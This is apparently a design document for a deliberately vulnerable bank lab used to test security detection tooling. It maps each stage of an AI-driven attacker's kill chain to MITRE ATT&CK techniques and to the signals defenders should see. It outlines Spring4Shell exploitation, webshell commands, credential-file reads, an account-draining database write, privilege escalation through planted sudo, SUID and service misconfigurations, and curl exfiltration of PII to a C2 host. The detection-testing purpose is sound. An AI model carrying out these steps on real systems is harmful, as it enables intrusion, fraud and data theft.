# Kill Chain — MITRE ATT&CK mapping & detection signals

This is the exact sequence the `sirius` attacker executes (identical in LLM and
`--scripted` modes), the artifact each stage leaves behind, and what a security
stack should observe. The attack is deliberately **loud, not evasive** — the
point is for your detection tooling to catch every stage and correlate them into
one incident.

Actors: 👩 **Susan Sterling** (victim, balance $5,000) · 🤖 **`sirius`** (AI
attacker in the external segment) · 🛡️ **your security stack** (endpoint/runtime + cloud).

| # | Stage | MITRE | What `sirius` does | Artifact / observable signal |
|---|-------|-------|--------------------|------------------------------|
| 0 | Baseline | — | Susan logs in from the web UI (`web` → `api` → `db`) | Normal auth + balance read; `transactions` login row. Establishes the benign baseline. |
| 1 | Recon | T1595 | `GET /api/health`, `GET /api/profile` from the external segment | Unusual inbound HTTP to the API from the attacker pod |
| 2 | Initial Access | **T1190** | Spring4Shell (CVE-2022-22965): POST crafted `class.module.classLoader.resources.context.parent.pipeline.first.*` params to `/api/profile`, reconfiguring Tomcat's AccessLogValve to write `shell.jsp` into `webapps/ROOT/` | **Tomcat process writes a `.jsp` file into the web root** — the signature Spring4Shell artifact; new executable content on a server workload |
| 3 | Execution | **T1059** | `GET /shell.jsp?pwd=j&cmd=id` (webshell → `/bin/sh -c`) | **Tomcat (`java`) spawns `sh`/child processes** — a web server should never fork shells |
| 4 | Credential Access | **T1552.001** | `cat .../WEB-INF/classes/application.properties` to read DB creds | Web process reads a secrets/config file; plaintext DB credentials harvested |
| 5 | Impact | **T1565.001** | `psql UPDATE customers SET balance=0 WHERE username=susan` from the compromised web tier | **DB write from the web tier draining an account**; balance goes $5,000 → $0 (visible live in the UI); new `transactions` row |
| 6 | Privilege Escalation | **T1548.003** | `sudo id` — `tomcat` → root via passwordless sudo (SUID `/usr/local/bin/backup` is an alternate path) | **uid→0 transition** under the Tomcat process tree; unexpected `sudo`/privilege change on a workload |
| 7 | Collection | **T1005** | Root `psql` bulk `SELECT` of the entire `customers` table (names, SSNs, emails, account numbers, balances, plaintext passwords) | **Bulk read of the crown-jewel PII table** by a newly-root process |
| 8 | Exfiltration | **T1041** | `curl` the CSV dump to `http://c2:9000/exfil` (external segment) | **Outbound data transfer from the web tier to an external host** — cross-segment egress of PII |

## Windows target (deploy/vm-windows)

The **same** kill chain runs against a Windows Server bank box
([`deploy/vm-windows/`](../deploy/vm-windows/)), selected with `TARGET_OS=windows`
([`sirius/src/config.js`](../sirius/src/config.js)). The stages and MITRE techniques are the
same; only the OS-native primitives (and thus the endpoint signals) differ:

| # | Stage | Windows variant | Observable signal on the Windows host |
|---|-------|-----------------|---------------------------------------|
| 2 | Initial Access (T1190) | Same Spring4Shell POST; JSP execs via `cmd.exe` | Tomcat writes `.jsp` under `C:\tomcat\webapps\ROOT\` |
| 3 | Execution (T1059.003) | webshell → `cmd.exe /c`; clean webshell dropped via `powershell -EncodedCommand` | Tomcat (`svc_tomcat`) spawns `cmd.exe` / encoded-command PowerShell |
| 4 | Credential Access (T1552.001) | `type ...\application.properties` | web process reads the config/secrets file |
| 5 | Impact (T1565.001) | `set PGPASSWORD=... && psql UPDATE ...` | DB write from the web tier draining the account |
| 6 | Privilege Escalation (**T1543.003**) | hijack the misconfigured LocalSystem **`SiriusBackup`** service: `sc config SiriusBackup binPath= ...` + `sc start` | `svc_tomcat` → **SYSTEM**; service-config change + service start; SYSTEM process spawned |
| 7–8 | Collection + Exfiltration (T1005, T1041) | the SYSTEM `.bat` runs `psql` bulk dump then `curl.exe` POST to the C2 | bulk PII read as SYSTEM; outbound `curl.exe` to the external C2 |

On Windows the privesc is a **service hijack** (T1543.003) rather than `sudo`/SUID (T1548) —
the misconfigured-service ACL is the planted foothold. The encoded-command PowerShell and the
`sc config`/`sc start` pair are high-signal Windows telemetry the XDR agent should correlate.

## Why the exploit actually works here (not simulated)

- **Vulnerable stack by design:** Spring MVC **5.3.17** WAR on **standalone
  Tomcat 9.0.60 / JDK 11** — all preconditions for CVE-2022-22965 (WAR
  deployment, non-embedded Tomcat, JDK 9+, affected Spring < 5.3.18).
- **Bindable POJO surface:** `ProfileController#updateProfile(CustomerForm)`
  binds arbitrary request params onto a bean — the exact data-binding sink the
  CVE abuses.
- **Writable web root:** the image `chown`s `$CATALINA_HOME` to `tomcat`, so the
  valve can write `shell.jsp` into `webapps/ROOT/`. Tomcat's global `*.jsp`
  mapping serves it even though the DispatcherServlet owns `/`.
- **Planted footholds:** the entrypoint runs Tomcat as unprivileged `tomcat`,
  then plants passwordless `sudo` **and** a SUID-root `/usr/local/bin/backup`, so
  the uid→0 jump is a real, observable transition.
- **Discoverable creds:** DB credentials live in `application.properties` inside
  the WAR (T1552.001) and in the process environment — multiple realistic paths.

## The correlated incident

Individually each event is suspicious; together they are unmistakable. A security
stack should link: `.jsp` write → `java` spawns `sh` → secrets file read → DB
write draining an account → uid→0 → bulk PII read → outbound to the external
segment — into **one** incident spanning the `api` workload, the `db`, and the
external `c2`, driven by the `sirius` pod. That single-timeline correlation across
endpoint/runtime and cloud is the value story.
